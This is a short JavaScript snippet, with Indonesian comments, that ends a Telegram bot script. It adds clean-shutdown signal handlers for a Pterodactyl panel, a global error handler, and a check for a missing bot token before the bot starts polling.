// [PENTING] Matikan bot dengan bersih saat panel restart (Anti Error Pterodactyl)
process.once('SIGINT', () => {
    console.log('SIGINT received, shutting down...');
    try { bot.stop('SIGINT'); } catch (_) {}
    process.exit(0);
});
process.once('SIGTERM', () => {
    console.log('SIGTERM received, shutting down...');
    try { bot.stop('SIGTERM'); } catch (_) {}
    process.exit(0);
});



// ==================== TELEGRAM BOT STARTUP ====================
// Register all handlers above before starting long polling.
bot.catch((err, ctx) => {
    console.error(`[TELEGRAM] Error pada update ${ctx?.update?.update_id ?? 'unknown'}:`, err?.message || err);
});

if (!tokenBot || tokenBot === 'ISI_TOKEN_BOT_BARU_DI_SINI') {
    console.error('[TELEGRAM] Token bot belum diatur. Isi TELEGRAM_BOT_TOKEN pada environment panel.');
} else {
    bot.launch()
        .then(() => {
            console.log(`[TELEGRAM] Bot aktif${bot.botInfo?.username ? ` sebagai @${bot.botInfo.username}` : ''}.`);
        })
        .catch((err) => {
            console.error('[TELEGRAM] Gagal menjalankan polling:', err?.message || err);
            process.exitCode = 1;
        });
}
